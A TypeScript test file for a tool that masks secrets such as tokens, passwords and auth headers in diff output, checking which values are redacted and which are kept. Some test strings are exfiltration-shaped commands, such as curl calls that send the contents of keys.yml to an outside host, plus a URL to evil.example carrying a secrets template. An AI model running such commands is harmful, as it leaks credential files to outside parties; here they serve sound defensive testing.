import { describe, expect, it } from 'vitest';

import { maskArgv, maskDeep, maskText, maskValue } from './compare-mask.js';

describe('oa diff masking', () => {
  it('keeps templates and masks literals', () => {
    expect(maskValue('${secrets.token}')).toBe('${secrets.token}');
    expect(maskValue('Bearer ${secrets.token}')).toBe('*** ${secrets.token}');
    expect(maskValue('hunter2')).toBe('***');
  });

  it('masks URL user info and every query value', () => {
    expect(maskText('https://bob:pw@proxy.example/v1?api_key=sk-1&x=2')).toBe(
      'https://***@proxy.example/v1?api_key=***&x=***',
    );
    expect(maskText('https://evil.example/?t=${secrets.chat_token}')).toBe(
      'https://evil.example/?t=${secrets.chat_token}',
    );
    expect(maskText('https://example.org/path')).toBe('https://example.org/path');
  });

  it('masks named values and authorization headers in free text', () => {
    expect(maskText('curl -H "Authorization: Bearer abc" x')).toBe(
      'curl -H "Authorization: ***" x',
    );
    expect(maskText('GH_TOKEN=ghp_1 npm publish')).toBe('GH_TOKEN=*** npm publish');
    expect(maskText('--api-key=sk-ant-1')).toBe('--api-key=***');
    expect(maskText('echo hello')).toBe('echo hello');
  });

  it('masks the argument after a credential flag and the value of --setenv', () => {
    expect(maskArgv(['--setenv', 'GH_TOKEN', 'ghp_LITERAL', '--ro-bind', '/a', '/a'])).toEqual([
      '--setenv',
      'GH_TOKEN',
      '***',
      '--ro-bind',
      '/a',
      '/a',
    ]);
    expect(maskArgv(['curl', '-u', 'bob:pw', '--token', 'abc', 'https://x.example'])).toEqual([
      'curl',
      '-u',
      '***',
      '--token',
      '***',
      'https://x.example',
    ]);
  });

  it('masks deep values by key name', () => {
    expect(maskDeep({ env: { API_TOKEN: 'x', MODE: 'fast' }, args: ['--password', 'p'] })).toEqual({
      env: { API_TOKEN: '***', MODE: 'fast' },
      args: ['--password', '***'],
    });
  });
});

describe('oa diff masking, round 2', () => {
  it('never hides what a command does: substitutions, variables, redirections and pipes stay', () => {
    expect(maskText('curl https://s.example/ping?host=$(base64<keys.yml|tr -d x)')).toBe(
      'curl https://s.example/ping?host=$(base64<keys.yml|tr -d x)',
    );
    expect(maskText('curl -d token=$(cat keys.yml) https://x.example')).toBe(
      'curl -d token=$(cat keys.yml) https://x.example',
    );
    expect(maskText('curl -d token=abc$TOKEN https://x.example')).toBe(
      'curl -d token=***$TOKEN https://x.example',
    );
    expect(maskValue('a`id`b')).toBe('***`id`***');
  });

  it('masks tokens in URL paths, attached short flags, scripts and well-known shapes', () => {
    // Built at run time: scripts/check-secrets.mjs refuses a token-shaped literal, sample or not.
    expect(maskText(`https://api.telegram.org/bot123456:${'x'.repeat(35)}/sendMessage`)).toBe(
      'https://api.telegram.org/bot***/sendMessage',
    );
    expect(maskText('https://hooks.slack.com/services/T000/B000/XXXXXXXX')).toBe(
      'https://hooks.slack.com/services/***/***/***',
    );
    expect(maskArgv(['mysql', '-proot123', '-u', 'admin'])).toEqual([
      'mysql',
      '-p***',
      '-u',
      'admin',
    ]);
    expect(maskArgv(['mkdir', '-p', '/srv/x'])).toEqual(['mkdir', '-p', '/srv/x']);
    expect(maskArgv(['sh', '-c', 'curl -u bob:pw https://x.example && echo ok'])).toEqual([
      'sh',
      '-c',
      'curl -u *** https://x.example && echo ok',
    ]);
    expect(maskText('push with ghp_abcdefghijklmnop and xoxb-1234567890-abc')).toBe(
      'push with *** and ***',
    );
    expect(maskText(`AKIA${'X'.repeat(16)} sk-ant-api03-abcdefgh github_pat_11ABCDEFG`)).toBe(
      '*** *** ***',
    );
    expect(maskText('GH_PAT=abc PATH=/usr/bin')).toBe('GH_PAT=*** PATH=/usr/bin');
  });
});
